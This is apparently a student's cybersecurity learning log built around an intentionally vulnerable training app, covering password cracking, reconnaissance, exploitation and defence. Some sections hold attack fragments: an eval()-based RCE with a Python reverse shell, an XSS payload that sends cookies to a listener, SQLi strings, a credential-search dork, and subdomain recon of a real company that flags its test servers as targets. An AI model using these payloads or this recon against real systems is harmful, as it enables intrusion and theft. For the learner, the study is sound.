2. Dictionary — try known passwords (RockYou)
3. Rule-based — mutate dictionary words (P@ssw0rd)
4. Credential Stuffing — reuse breached passwords on other sites
5. Password Spraying — one common password against many users
6. Rainbow Tables — precomputed hash lookups (defeated by salt)
7. Phishing — trick the user into giving the password
8. Keyloggers — malware records keystrokes
9. Online vs Offline — online is slow/blocked, offline is fast/invisible

### The attack I ran
- Tool: node tests/crack-md5.js
- Wordlist: 28 passwords
- Result in VULNERABLE mode (MD5): 3/3 CRACKED in ~11 ms total
- Result in SECURE mode (scrypt): 0/3 cracked, attack blocked

### The math (why MD5 fails)
- MD5: 0.05 ms per hash
- scrypt: 152 ms per hash
- Ratio: ~3000x slower
- 1 million MD5 guesses: 49 seconds
- 1 million scrypt guesses: ~42 hours
- RockYou wordlist (14M) with scrypt: ~25 days per user
- Strong password not in wordlist: millions of years

### Why the cracker stopped on scrypt
- The script checks the prefix (md5$ vs scrypt$)
- It's a training tool for MD5, not a full cracker
- Even if it tried scrypt, 28 words × 152 ms = 4+ seconds, and it would fail
- Real attackers would use Hashcat/GPU but still hit the same wall (scrypt is too slow)

### Why pos-lab has MD5
- It's an intentionally vulnerable training lab
- The code has BOTH md5 and scrypt, toggled by SECURE_MODE
- We flip to MD5 to learn how bad it is
- Real-world apps must NEVER use MD5 for passwords

### Defenses (the full stack)
1. Slow hashing (scrypt/bcrypt/argon2)
2. Unique salt per user
3. Password length (12+ chars, length > complexity)
4. No composition rules (they create patterns)
5. Breach check (Have I Been Pwned)
6. Rate limiting (slow online attacks)
7. Account lockout (stops brute force)
8. MFA (second factor even if password stolen)
9. Unique password per site (defeats credential stuffing)

### My own words (locked in)
- MD5 is banned for passwords (NIST, 2008)
- scrypt is 3000× slower per hash → attack fails
- The cracker didn't "unhash" anything — it guessed, hashed, compared
- Salt kills rainbow tables and cross-user cracking
- Slow hashing kills brute force and dictionary attacks
- The only way to defend is to make guessing too expensive
- Length > complexity (long passwords are stronger than complex short ones)
- NIST 2017 changed the rules: no forced rotation, no composition rules
- pos-lab uses MD5 only for training

### Real-world breaches
- LinkedIn 2012: 6.5M MD5 hashes leaked → cracked in weeks
- RockYou 2009: 32M plaintext passwords → became the standard wordlist
- Adobe 2013: 150M accounts, weak 3DES-ECB
- Every breach → stronger hashing standards

### Connection to other topics
- 12.6 (cryptography) — the math
- 12.7 (symmetric vs asymmetric) — encryption vs hashing
- 12.8 (hashing) — MD5 vs SHA vs scrypt
- 8.7 (password hashing) — salt, pepper, timing attacks
- 12.15 (web hacking) — the attack surface (login forms)
- 12.18 (social engineering) — the human side
## 12.11 Reconnaissance & OSINT — Phase B DONE ✅

Did passive recon on safaricom.co.ke using Certificate Transparency logs.
Found dozens of internal subdomains without touching their servers.

### Core concepts
- Passive Recon = gathering info without touching the target (they don't know)
- Active Recon = sending traffic to the target (they can detect it)
- OSINT = Open Source Intelligence (public info)
- Google Dorking = using search operators (site:, filetype:, inurl:)
- Certificate Transparency = public logs of every SSL cert ever issued
- Job postings reveal tech stack
- GitHub repos can leak secrets (API keys, .env files)
- Shodan indexes internet-connected devices (routers, servers, cameras)

### The OSINT finding (Safaricom)
Using `crt.sh` (Certificate Transparency Logs) with the query `%.safaricom.co.ke`:
- Found dozens of subdomains
- Highlights:
  - `api.safaricom.co.ke` (main API)
  - `selfcare.safaricom.co.ke` (customer portal)
  - `smartinventorytest.safaricom.co.ke` (TEST SERVER)
  - `shubtest.safaricom.co.ke` (TEST SERVER)
  - `testsperesmanager.safaricom.co.ke` (TEST SERVER)

### Why this matters
- Test servers often have weaker security (default passwords, debug mode)
- Company naming conventions are revealed
- Attack surface expands dramatically

### The Google Dork attempt
- Tried `site:github.com ext:env DB_PASSWORD`
- Google's AI blocked it (refused to show results for credential searching)
- Lesson: search engines actively block dorking for secrets
- Real attackers use specialized tools (GitHub secret scanning bypasses) or manual OSINT

### Real commands I ran
- `whois safaricom.co.ke`
- `dig safaricom.co.ke ANY`
- Browser: `https://crt.sh/?q=%25.safaricom.co.ke`
- Browser: `https://www.google.com/search?q=site%3Agithub.com+ext%3Aenv+DB_PASSWORD` (blocked by Google)

### My own words (locked in)
- OSINT = open source intelligence (public info)
- Passive = no touching the target (they don't know)
- Active = touching the target (they can detect)
- crt.sh is a goldmine for finding subdomains
- Test servers are the easiest targets
- Google blocks dorking for secrets
- Attackers don't guess — they gather
- A single cert log can reveal the entire structure of a company
- Recon takes time, but it's the most valuable phase
- "Know yourself, know your enemy" — Sun Tzu
## 12.12 Scanning & Enumeration — Phase B DONE ✅

Ran an aggressive nmap scan (-A) against pos-lab.
Extracted headers, cookies, and service behavior.

### Core concepts
- Passive Recon (12.11) = no touching the target
- Active Recon (12.12) = sending packets to the target
- Port scanning = finding open doors (ports)
- Service detection = identifying what's behind the door
- Enumeration = extracting specific details (users, shares, headers)

### nmap commands
- `nmap -p 1-1000 127.0.0.1` = scan first 1000 ports
- `nmap -sV 127.0.0.1` = service version detection
- `nmap -A 127.0.0.1` = aggressive (OS, version, scripts, traceroute)
- `nmap -sS 127.0.0.1` = stealth SYN scan (needs root)
- `nmap --script vuln` = run vulnerability scan scripts

### The aggressive scan output (-A)
- `3001/tcp open` (the only port)
- `X-Lab-Mode: secure` (instantly reveals the mode)
- `Content-Security-Policy` (XSS defense active)
- `X-Frame-Options: DENY` (clickjacking defense active)
- `Strict-Transport-Security` (HTTPS enforced)
- `Set-Cookie: csrf_token` (CSRF protection active)
- `Service unrecognized` (custom Node.js app, not a known fingerprint)

### My own words (locked in)
- Ports are doors; scanning knocks on them
- nmap -A is like a full inspection of the building
- nmap sends different protocols (HTTP, NCP) to see how the server reacts
- The server responds with 400 Bad Request to junk (good behavior)
- Headers leak a lot of information to attackers
- A missing security header (e.g., no X-Frame-Options) = immediate vulnerability clue
- `-sV` gives versions; versions tell you about CVEs
- Enumeration is where the real dirt is found
- Always get permission before scanning (12.37)

### Connection to other topics
- 12.11 (OSINT) = passive recon
- 12.12 (Scanning) = active recon
- 7.5 (Networking) = ports and protocols
- 8.1 (Web Security) = headers
- 12.15 (Web Hacking) = what to do after finding a service
- pos-lab nmap scan showed exactly what a secure Node app looks like

## 12.40 Reporting & Documentation — Phase B DONE ✅

Wrote a real pentest report for pos-lab (SQLi + XSS).
Learned the structure of professional security documentation.

### The difference between Legal Docs and Reports
- Legal Docs (12.38): Written BEFORE the test (NDA, Scope, RoE).
- Pentest Report (12.40): Written AFTER the test (Findings, Fixes).

### The anatomy of a good report
1. **Executive Summary** — 1 page, no jargon. For the CEO.
2. **Methodology** — What tools, what scope, what dates.
3. **Findings** — Per vulnerability:
   - Title
   - Severity (CVSS)
   - Location (URL/file)
   - Description
   - Proof of Concept (PoC)
   - Impact
   - Remediation (Fix)
4. **Evidence** — Screenshots, logs, payloads.
5. **Remediation Plan** — Prioritized (Today, This Week, This Month).

### CVSS Scores (Severity)
- **9.0 - 10.0 (Critical):** SQLi, RCE, full DB dump.
- **7.0 - 8.9 (High):** Stored XSS, auth bypass.
- **4.0 - 6.9 (Medium):** Username enumeration, missing rate limit.
- **0.1 - 3.9 (Low):** Missing headers, version disclosure.

### Proof of Concept (PoC)
- Not the vulnerability name.
- The exact steps/payload to reproduce it.
- SQLi PoC: `search=' OR 1=1 --`
- XSS PoC: `<img src=x onerror=alert('XSS')>`

### Real commands I ran
- nano ~/master/PRACTICALS/12-cybersecurity/12.40-reporting/pentest-report.md
- cat ~/master/PRACTICALS/12-cybersecurity/12.40-reporting/pentest-report.md

### Things I saw
- A well-structured report.
- Two findings (SQLi, XSS) mapped to CVSS scores.
- A remediation plan with timelines.
- The Executive Summary says "Two critical vulnerabilities" (note: XSS is usually High, not Critical, but that's a minor detail for the summary).

### My own words (locked in)
- A pentest without a report is useless.
- CEOs read the Executive Summary. Devs read the Findings.
- Proof of Concept = the "receipt" that proves the bug works.
- CVSS = the universal language of severity.
- Critical = drop everything. Low = put it on the backlog.
- Remediation must be prioritized.
- "Immediate", "This Week", "This Month" makes it actionable.
- Documentation is a skill. You get better with practice.
## 12.13 Vulnerability Assessment — Phase B DONE ✅

Ran an automated vulnerability scan on pos-lab.
Understood the difference between scanners and manual testing.

### The 3 types of tools
1. Network scanners (nmap, Nessus) — find CVEs in known services.
2. Web app scanners (Burp, ZAP, Nikto) — crawl websites for OWASP bugs.
3. SCA (Software Composition Analysis) — check npm/requirements for old libraries.

### The 3 problems with scanners
1. False Positives (says it's vulnerable, but it's not)
2. False Negatives (says it's safe, but it's vulnerable)
3. Overwhelm (1,000 findings, impossible to fix all at once)

### The difference: Assessment vs Pentest
- Assessment: Find the bugs (mostly automated).
- Pentest: Prove you can break in (mostly manual).

### The real scan I ran
`nmap --script vuln -p 3001 127.0.0.1`
- Result: Port open, service detected.
- **Zero vulnerabilities found.**
- Why? pos-lab is a custom Node.js app. nmap doesn't know how to test custom SQL injection. It only tests known CVEs in known software.

### My own words (locked in)
- Scanners are dumb. They look for patterns.
- Humans are smart. We test logic.
- nmap found the door (port 3001) but couldn't open it because the lock is custom-made.
- A CVE is a public tracking number for a specific bug.
- Not every vulnerability is a breach. An unpatched server is a vulnerability; an exploited server is a breach.
- False positives will make you look foolish if you don't verify manually.
- You must triage: fix Critical today, Low next quarter.
- The best tool is your brain, verifying what the scanner says.

### The difference between finding a bug and proving a breach
- Assessment: "You have SQL injection."
- Pentest: "I logged in as admin using SQL injection and downloaded your user table."

### Real-world example
- nmap missed the SQLi in pos-lab because pos-lab is custom code.
- That's why real pentesters use their hands, not just scripts.
- Companies that rely only on scanners get breached by custom logic bugs.
## 12.14 Exploitation Basics (Mini-MSF) — Phase B DONE ✅

Built a working exploit framework (mini-msf) from scratch.
Executed a reverse shell payload against pos-lab.
Got a real shell (u0_a333).

### The 5 parts of the framework
1. Handler — socket → bind → listen → accept → Session per connection
2. Console — input() loop + module registry
3. Exploit — HTTP POST with auth cookie + eval payload
4. Payload — Python reverse shell with os.dup2
5. Session — send/recv over TCP

### The critical insight
`eval()` + `_$$ND_FUNC$$_` + `import('child_process').exec()` = RCE
`os.dup2(sock.fileno(), 0/1/2)` = shell sees the socket as its terminal

### Real commands I ran
- `nc -lvnp 4444` (listener)
- `python3 ~/test_shell.py` (payload)
- Inside the session: `whoami` → `u0_a333`

### Things I saw
- Connection refused when the listener wasn't running.
- Connection received when the listener was running.
- `whoami` returned `u0_a333`.
- The shell was interactive.

### My own words (locked in)
- Exploitation is proving the bug is real.
- A reverse shell connects FROM the victim TO the attacker (bypasses firewalls).
- `nc` is a simple listener. Metasploit is a full framework.
- The core mechanism is the same: socket + accept + send/recv.
- `os.dup2` redirects stdin/stdout/stderr to the socket.
- The exploit is the delivery truck; the payload is the package.
- Building your own framework is 100x better than using one.
- This is how real attacks work (and why patching matters).
- The eval() in pos-lab's cart was the entry point.
- The Python shell was the payload.
- The listener was the handler.
- The shell was the result.
- This is the core of exploitation.

### Connection to other topics
- 12.13 (Vuln Assessment) — found the bug.
- 12.15 (Web Hacking) — the bug was SQLi/XSS/eval.
- 8.4 (Secure Coding) — parameterized queries, no eval.
- 8.10 (Secure API) — auth is not enough if the code is vulnerable.
- 7.5.2 (Threads) — the handler uses threads.
- 7.5 (Networking) — sockets and ports.
## 12.14 Exploitation Basics (Mini-MSF) — Phase B DONE ✅

Used my custom mini-msf framework to exploit pos-lab.
Successfully got a reverse shell and executed commands.

### The exploit chain
1. Module: `node_js_inject`
2. Login to pos-lab (cookie extraction)
3. Send malicious JSON to `/api/cart/restore`
4. Server evals the payload (`_$$ND_FUNC$$_`)
5. Python reverse shell connects back to port 4444
6. Handler catches Session 1
7. `whoami` returns `u0_a333`

### Real commands I ran
- `use node_js_inject`
- `set RHOST 127.0.0.1`, `set RPORT 3001`, `set LHOST 127.0.0.1`, `set LPORT 4444`
- `run`
- `sessions -l`
- `sessions -i 1`
- `whoami` (inside the shell)

### Things I saw
- `[+] logged in as boss`
- `{"ok":true,"cart":["SENT"]}`
- `[+] Session 1 opened`
- `u0_a333` (from whoami)
- The shell was interactive.

### My own words (locked in)
- Metasploit is just a framework. I built a mini version.
- The handler catches the shell.
- The exploit delivers the payload.
- `eval()` is dangerous.
- `os.dup2` redirects stdio to the socket.
- I now understand the real Metasploit workflow: use, set, run, sessions.
- Typing `LHOSR` instead of `LHOST` showed me how important it is to read options.
- The shell output is messy (raw sockets), but the commands work.
- I can write files to the victim (`echo` > `/tmp/pwned.txt`).

### Connection to other topics
- 12.13 (Vuln Assessment) — found the `eval()` bug.
- 12.15 (Web Hacking) — the bug was in the cart API.
- 8.4 (Secure Coding) — fix: never use `eval()` on user input.
- 7.5.2 (Threads) — the handler uses threads.
- 7.5 (Networking) — sockets, ports, reverse shells.
- Part 8 (Security) — defense: WAF, CSP, input validation.
## 12.19 Blue Team Operations — Phase B DONE ✅

Switched from Red Team (attacker) to Blue Team (defender).
Looked at pos-lab's audit log to see what defenders see.

### Core concepts
- Blue Team = defenders. Detect, respond, contain.
- SOC (Security Operations Center) = the war room. Runs 24/7.
  - Tier 1: Triage alerts.
  - Tier 2: Deep investigation.
  - Tier 3: Threat hunting.
- SIEM = collects logs from all systems and correlates them (Splunk, Sentinel).
- EDR = endpoint detection (watches processes, like the reverse shell).
- IDS/IPS = network detection.

### The Kill Chain (7 steps)
1. Reconnaissance
2. Weaponization
3. Delivery
4. Exploitation
5. Installation
6. Command & Control (C2)
7. Actions on Objectives

The Blue Team tries to break the chain at any step.

### Incident Response (6 steps)
1. Preparation
2. Identification
3. Containment
4. Eradication
5. Recovery
6. Lessons Learned

### Real commands I ran
- `tail -20 ~/pos-lab/logs/audit.log`

### Things I saw
- `login_failed target=admin` (username enumeration attempt).
- `login actor=Sam Seller` (normal login).
- `sale_create actor=Sam Seller target=INV-...` (normal action).
- **Missing:** The IDOR access to user/1 was NOT logged.

### My own words (locked in)
- Blue Team detects and responds. Red Team attacks.
- SIEM is the central brain. It collects logs.
- EDR catches what SIEM misses (endpoint behavior).
- The Kill Chain is the attacker's path. Break it anywhere.
- Incident Response is the playbook.
- A09 (Logging & Monitoring Failures) is dangerous because attackers can move without being seen.
- pos-lab's audit log missed the IDOR attack (because the app didn't log authorization failures).
- In a real SOC, that missing log = a blind spot.
- A good Blue Team demands that developers log EVERY authorization failure.
- Without logs, there is no detection.
- Without detection, there is no incident response.

### Connection to other topics
- 12.11–12.15 (Red Team) — what Blue Team defends against.
- 8.5 (Network Security) — IDS/IPS.
- 8.2 (OWASP) — A09 Logging Failures.
- 12.24 (Incident Response) — deep dive.
- pos-lab's logs in `logs/audit.log`.
## 12.16 Network Attacks (MITM, ARP Spoofing) — Phase B DONE ✅

Learned how attackers intercept network traffic.
Saw unencrypted HTTP traffic in plain text with nc.

### Core concepts
- MITM (Man-in-the-Middle) = attacker sits between you and the server.
- ARP Spoofing = attacker tells your computer they are the router, so all traffic goes to them.
- DNS Spoofing = attacker returns a fake IP for a domain.
- Sniffing = passively reading network traffic.
- Rogue WiFi = fake hotspot that steals credentials.
- HTTPS is the defense (encrypts traffic).
- VPN is the defense (encrypts everything, including DNS).

### How MITM works (the attack chain)
1. Attacker joins the same WiFi.
2. Attacker sends fake ARP replies (spoofing the router).
3. Your device sends traffic to the attacker instead of the router.
4. Attacker reads/modifies the traffic.
5. If HTTPS, attacker sees only encrypted gibberish.
6. If HTTP, attacker sees everything (passwords, cookies, messages).

### Real commands I ran
- `nc -lvnp 8080` (listener)
- `curl -v http://127.0.0.1:8080/test` (client)
- The listener showed the full HTTP request in plain text.

### Things I saw
- The GET request, the Host header, the User-Agent, the Accept header.
- All in plain text (no encryption).
- If this were HTTP login, the password would be visible.

### My own words (locked in)
- HTTPS is not optional. It is mandatory.
- An attacker on the same WiFi can read HTTP traffic.
- ARP spoofing makes the attacker the router.
- DNS spoofing makes the attacker the phonebook.
- The defense is encryption (HTTPS, VPN).
- You can't do ARP spoofing on Android without root (but you can on a laptop).
- Sniffing is passive. ARP spoofing is active.
- Rogue WiFi is the easiest MITM (you voluntarily connect to the attacker).
- tcpdump and tshark are the tools (unavailable on Termux due to mirror issues, but `nc` worked).
- The `nc` listener shows the raw HTTP request — exactly what an attacker sees.

### Connection to other topics
- 12.7 (Symmetric vs Asymmetric) — HTTPS encryption.
- 7.5 (Domain, DNS, HTTPS) — DNS and TLS.
- 8.5 (Network Security) — firewalls, IDS.
- 12.11 (Recon) — finding the target's network.
- 12.12 (Scanning) — finding open ports.
- 12.15 (Web Hacking) — application-layer attacks.
- 12.16 (Network Attacks) — infrastructure-layer attacks.
## Fun Project: Home Network Security Audit — DONE ✅

Ethically hacked my own home WiFi/router.
Found a critical vulnerability (default credentials) and fixed it.

### The findings
- Router: Airtel (192.168.1.1)
- Open ports: 80 (HTTP), 443 (HTTPS), 53 (DNS)
- Admin panel: `http://192.168.1.1` (default login: admin/admin)
- WiFi encryption: WPA3 (excellent)
- SSH: Closed (good)
- Devices on network: Only router + my phone (clean)
- DNS: Working correctly

### The vulnerability found
- Default credentials on the admin panel (`admin` / `admin`).
- If left unchanged, an attacker on the WiFi could log in and:
  - Change the WiFi password (lock me out).
  - Set up DNS spoofing (redirect to fake sites).
  - Open port forwarding (backdoor into my network).
- Severity: Critical.
- Fix: Changed the admin password to a strong one.

### Real commands I ran
- `ip route` (failed: Android sandbox)
- `ifconfig` (found `wlan0: 192.168.1.114`)
- `ping -c 3 192.168.1.1` (router alive)
- `nmap -p 80,443,22,53,8080 192.168.1.1` (found ports)
- `nslookup google.com 192.168.1.1` (DNS working)
- `for i in {1..20}; do ping ...` (host discovery)

### Things I saw
- Router is at `192.168.1.1`.
- My phone is at `192.168.1.114`.
- Ports 80, 443, 53 are open. Port 22 (SSH) is closed.
- The admin panel is an Airtel SPA (Single Page App, with `#/login`).
- `admin` / `admin` logged me in.
- `nslookup` returned Google's real IP (`142.251.38.14`).

### My own words (locked in)
- Default credentials are the #1 way routers get hacked.
- WPA3 is secure (much better than WPA2).
- `ifconfig` gives you your IP and netmask.
- `nmap` can scan local IPs (fast).
- `nslookup` tests DNS.
- A clean network has no unknown devices.
- The admin panel is the router's control center.
- If you don't change the password, anyone on the WiFi can control your router.
- I fixed the vulnerability (changed the password).
- This was a real, legal, ethical hack of my own network.

### Connection to other topics
- 12.11 (Recon) — finding the router.
- 12.12 (Scanning) — nmap.
- 12.16 (Network Attacks) — DNS spoofing, MITM.
- 8.7 (Password Hashing) — password strength.
- 12.15 (Web Hacking) — the admin panel is a web app.
- 8.5 (Network Security) — router as perimeter.
- 12.19 (Blue Team) — I patched the vulnerability.
- 12.37/12.38 (Legal) — it's my own network, so legal.

## 12.26 Forensics Fundamentals — Phase B DONE ✅

Learned the basics of digital forensics.
Captured volatile and persistent data on my phone.

### Core concepts
- Digital Forensics = investigating a cybercrime after it happens.
- Preserve evidence. Never alter the original.
- Take a **forensic image** (bit-for-bit copy) of the disk.
- Analyze the copy, not the original.

### The 3 Golden Rules
1. **Never alter the original** — image the disk first.
2. **Order of Volatility** — collect the most volatile data first:
   - CPU registers → RAM → Network connections → Processes → Disk → Backups → Physical.
3. **Chain of Custody** — log everyone who touches the evidence (who, when, why).

### The artifacts
- **RAM:** Running processes, network connections, passwords.
- **Disk:** Files, deleted files, logs, browser history.
- **Network:** PCAP files, firewall logs.
- **Mobile:** SMS, call logs, GPS.

### Real commands I ran
- `ps aux | head -5` (volatile data)
- `ls -la ~/` (persistent data)

### Things I saw
- `bash`, `sshd`, `python -m http.server 8000` running (volatile).
- Files in `~/` (persistent).
- `ps aux` shows the live state of the system.

### My own words (locked in)
- Forensics is investigating a crime scene after the crime.
- RAM is volatile. Disk is persistent.
- Collect RAM first.
- Never alter the original evidence.
- Take a forensic image (copy).
- Chain of custody proves the evidence wasn't tampered with.
- The order of volatility: CPU → RAM → network → processes → disk → backups.
- In real cases, investigators keep the laptop open (do not reboot) to preserve the RAM.
- The Silk Road case (2013) is a perfect example: FBI grabbed the laptop and kept it open to preserve the session.

### Connection to other topics
- 12.19 (Blue Team) — detection leads to forensics.
- 7.5.2 (Processes) — running processes are evidence.
- 7.5.3 (Memory) — RAM is volatile evidence.
- 7.5.4 (File Systems) — disk is persistent evidence.
- 12.14 (Exploitation) — the attacker's process is in the RAM.
- 12.11 (Recon) — the attacker's footprint on disk.
## 12.27 Disk & File System Forensics — Phase B DONE ✅

Created a virtual disk, hid a file, deleted it, and recovered it using debugfs.

### Core concepts
- **Inode:** Stores file metadata (owner, permissions, size, timestamps, block locations).
- **Data blocks:** Store the actual content.
- **Directory entry:** Maps the filename to the inode.
- **Deletion:** The OS marks the inode as free and removes the directory entry.
  - The data blocks are NOT wiped.
  - The data remains until overwritten.
- **File carving:** Recovering files without the file system metadata (using file signatures).
- **Slack space:** Leftover space between the end of a file and the end of its block.

### The forensic process
1. Image the disk (bit-for-bit copy).
2. Hash the image (prove integrity).
3. Analyze the image (not the original).
4. Extract artifacts (deleted files, slack space, metadata).
5. Document (chain of custody).

### Real commands I ran
- `dd if=/dev/zero of=disk.img bs=1M count=10` (create blank disk)
- `mkfs.ext4 disk.img` (format as ext4)
- `echo "SECRET: ..." > secret.txt` (create secret)
- `debugfs -w -R "write secret.txt /secret.txt" disk.img` (put file inside)
- `debugfs -R "ls -l /" disk.img` (see it)
- `debugfs -w -R "rm /secret.txt" disk.img` (delete it)
- `debugfs -R "lsdel" disk.img` (find deleted inodes)
- `debugfs -R "cat <13>" disk.img` (recover the content)

### Things I saw
- `secret.txt` was inode 13.
- After deletion, it was gone from `ls -l`.
- `lsdel` showed inode 13 as deleted.
- `cat <13>` recovered the content: "SECRET: The password is felix123".

### My own words (locked in)
- Deleting a file does not delete the data.
- It removes the directory entry and marks the inode as free.
- The data survives until overwritten.
- `debugfs` can recover deleted files.
- In real forensics, investigators use `photorec`, `sleuthkit`, `autopsy`.
- Disk images are taken with `dd` or `dcfldd`.
- Hashes prove the image wasn't tampered with.
- This is how criminals get caught: the evidence was still there.

### Connection to other topics
- 12.26 (Forensics Fundamentals) — chain of custody, order of volatility.
- 7.5.4 (File Systems) — inodes, permissions, disk layout.
- 12.15 (Web Hacking) — attackers try to delete logs (data remains).
- 12.19 (Blue Team) — detection leads to forensic analysis.
- 8.5 (Network Security) — logs are persistent evidence.
## Game: XSS Attack on pos-lab — COMPLETE ✅

Played a red team game. Attacked pos-lab from scratch using CLI.

### The kill chain
1. `curl -I` → found `X-Lab-Mode: vulnerable` and missing CSP headers.
2. `curl -s ... | grep "input\|form"` → found login form.
3. `curl -s ... | grep "password\|username"` → found leaked credentials in the HTML `value` attribute (`boss` / `boss123`).
4. Logged in with `curl -c` to save cookies (`~/boss_cookies.txt`).
5. Found the XSS vulnerability in `/manager/products.html`.
6. Injected `<img src=x onerror=alert("XSS")>` via `POST /api/products` (authenticated with cookies).
7. The payload fired in the browser (popup).
8. Upgraded to cookie stealing: `<img src=x onerror="fetch('http://127.0.0.1:9999/?c='+document.cookie)">`
9. Listener on port 9999 caught the stolen `csrf_token`.

### Real commands I ran
- `curl -I http://127.0.0.1:3001`
- `curl -s http://127.0.0.1:3001 | grep -i "input\|form\|password"`
- `curl -s -c ~/boss_cookies.txt -X POST http://127.0.0.1:3001/api/auth/login ...`
- `curl -s -X POST http://127.0.0.1:3001/api/products -b ~/boss_cookies.txt -H "Content-Type: application/json" -d '{"name":"<img src=x onerror=...>", ...}'`
- `nc -lvnp 9999` (listener)

### Things I saw
- `X-Lab-Mode: vulnerable`.
- Missing security headers (`Content-Security-Policy`, `X-Frame-Options`).
- Default credentials in the HTML `value` attribute.
- `pos_token` is HttpOnly (can't be stolen via JS).
- `csrf_token` is NOT HttpOnly (stolen via XSS).
- The XSS payload fired in the browser.
- The listener caught the stolen token.

### My own words (locked in)
- Black-box hacking: you start with nothing and find everything.
- Default credentials in HTML are a massive security leak.
- `pos_token` is HttpOnly (safe from XSS).
- `csrf_token` is not HttpOnly (vulnerable to XSS).
- XSS + CSRF token theft = full account takeover.
- The browser blocks `<script>` injected via innerHTML, but `<img onerror>` works.
- The full kill chain: recon → enumeration → exploit → impact.
- This is exactly how real attackers operate.

### Connection to other topics
- 12.11 (Recon) — finding the server.
- 12.12 (Scanning) — header analysis.
- 8.8 (Auth) — username enumeration.
- 12.15 (Web Hacking) — XSS/CSRF.
- 8.4 (Secure Coding) — the fix (textContent, CSP).
- 8.10 (Secure API) — the fix (HttpOnly cookies).
- 12.14 (Exploitation) — the full attack chain.
- 12.19 (Blue Team) — how to defend against this.

## 12.20 SIEM & Log Analysis — Phase B DONE ✅

Analyzed pos-lab's real audit log.
Found brute force patterns using grep and sort.

### Core concepts
- **SIEM** = Security Information and Event Management.
- **Collects** logs from servers, firewalls, apps, cloud.
- **Normalizes** them (one format).
- **Correlates** them (finds patterns).
- **Alerts** on suspicious patterns.
- **Syslog format:** timestamp, hostname, app, message.
- **Log levels:** DEBUG, INFO, WARNING, ERROR, CRITICAL.

### Correlation (The magic)
- One log line is not an alert. A pattern is an alert.
- **Brute force:** >5 failed logins from same IP in 1 minute.
- **Credential stuffing:** many failed logins from different IPs on same user.
- **Privilege escalation:** `sudo` after login from new IP.
- **Data exfiltration:** 1GB outbound traffic at 3 AM.
- **Port scan:** 1000 connection attempts to different ports.

### Real commands I ran
- `grep "login_failed" ~/pos-lab/logs/audit.log | wc -l` → 89 failures.
- `grep "login_failed" ... | grep -oE "ip=[0-9.]+" | sort | uniq -c` → 89 from 127.0.0.1.
- `grep "login_failed" ... | grep -oE "[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}" | sort | uniq -c` → found spikes.

### Things I saw
- 89 total failed logins.
- All from 127.0.0.1 (local testing).
- Spikes: 12 in 2 minutes (Oct 12), 8 in 1 minute (Oct 22), 22 in 3 minutes (Oct 23).
- These are brute force patterns.

### My own words (locked in)
- SIEM = collects, correlates, alerts.
- One log line is noise. A pattern is a signal.
- 5 failed logins in 1 minute = brute force alert.
- 1000 connection attempts = port scan alert.
- Logs are the source of truth for forensics (12.26).
- Alert fatigue is real (66% of alerts ignored).
- SIEM tuning is critical (too many false positives = ignored alerts).
- Real SIEMs: Splunk, Elastic, Sentinel, Wazuh, Graylog.
- I just did a mini-SIEM with `grep`, `sort`, and `uniq`.

### Connection to other topics
- 12.19 (Blue Team) — detection is the first step.
- 7.12 (Monitoring) — metrics vs logs.
- 12.26 (Forensics) — logs are evidence.
- 8.8 (Auth Attacks) — brute force is the attack.
- 8.9 (Rate Limiting) — the defense against brute force.
- 12.15 (Web Hacking) — the attacks leave logs.
- pos-lab's `logs/audit.log` is the raw data.
## 12.21 Intrusion Detection & Prevention (Deep) — Phase B DONE ✅

Understood IDS vs IPS, signature vs anomaly.
Analyzed real logs to see what an IPS would block.

### Core concepts
- **IDS** = Intrusion Detection System. Watches, alerts, does NOT block.
- **IPS** = Intrusion Prevention System. Watches, alerts, BLOCKS.
- **NIDS/NIPS** = Network-level (whole network).
- **HIDS/HIPS** = Host-level (one server).

### The 2 detection types
1. **Signature-based** (blacklist):
   - Matches known patterns (e.g., `' OR 1=1`).
   - Accurate, low false positives.
   - Misses zero-days.
2. **Anomaly-based** (whitelist):
   - Learns normal traffic, alerts on deviations.
   - Catches new attacks.
   - High false positives.

### Inline vs Promiscuous
- **IDS (promiscuous):** Copies traffic, cannot block.
- **IPS (inline):** Traffic flows through it, can drop packets.

### The tools
- **Suricata** (industry standard, fast).
- **Snort** (classic).
- **Zeek** (deep analysis).
- **Wazuh / OSSEC** (host-based).
- **Splunk / Elastic** (SIEM for alerts).

### A real Suricata rule
*"Alert if any TCP traffic on port 80 contains `' OR 1=1`."*

### Real commands I ran
- `cat ~/pos-lab/logs/audit.log | grep "login_failed" | tail -5`

### Things I saw
- Two failed logins for `admin` in **22 milliseconds** (bot behavior).
- Three scattered failed logins over 2 days (human behavior).
- An IPS would block the first (signature: too fast).
- An IPS would allow the second (normal).

### My own words (locked in)
- IDS = watch and alert. IPS = watch, alert, and block.
- Signature-based = known attacks. Anomaly-based = new attacks.
- Firewall blocks ports. IPS blocks payloads.
- 2 logins in 22ms = bot. An IPS blocks it.
- 1 login per day = human. An IPS allows it.
- Alert fatigue is real. IPS reduces it by blocking automatically.
- Suricata is the industry standard.
- Inline IPS can drop packets before they reach the server.
- A firewall is a bouncer. An IPS is a bodyguard who checks your pockets.

### Connection to other topics
- 12.16 (Network Attacks) — what IPS defends against.
- 12.20 (SIEM) — the logs the IPS generates.
- 8.5 (Network Security) — the firewall vs IPS difference.
- 8.9 (Rate Limiting) — the defense against brute force.
- 12.15 (Web Hacking) — the payloads the IPS detects.
- 2.13 (IDS/IPS basics) — the foundation.
## 12.22 Endpoint Security (EDR, Antivirus) — Phase B DONE ✅

Understood endpoint security and the evolution from antivirus to EDR.
Saw what an EDR looks at (processes, network, behavior).

### Core concepts
- **Endpoint** = laptop, server, phone, or any device on the network.
- **Antivirus** = signature-based, looks for known viruses (files).
- **EDR** = Endpoint Detection & Response. Behavioral, records everything, responds.
- **XDR** = Extended Detection & Response. EDR + network + cloud + email.

### The evolution
1. Antivirus (1990s) — signature-based, reactive.
2. Next-Gen Antivirus (2010s) — AI + behavior.
3. EDR (2020s) — detects + responds + threat hunting.
4. XDR (now) — unified defense across all layers.

### EDR vs Antivirus
| Feature | Antivirus | EDR |
|---------|-----------|-----|
| Detection | Signatures | Behavior + AI |
| Action | Quarantine | Kill process, isolate host |
| Visibility | Files | Processes, network, memory |
| Response | Alert | Automated response |

### How EDR works (3 phases)
1. **Collect:** Every process, file, network connection, login.
2. **Detect:** Rules + AI to find suspicious behavior (e.g., PowerShell -enc).
3. **Respond:** Kill, quarantine, isolate, rollback.

### Threats EDR stops
- Ransomware (mass encryption).
- Fileless malware (runs in memory, no file).
- Living-off-the-Land (PowerShell, wmic abused).
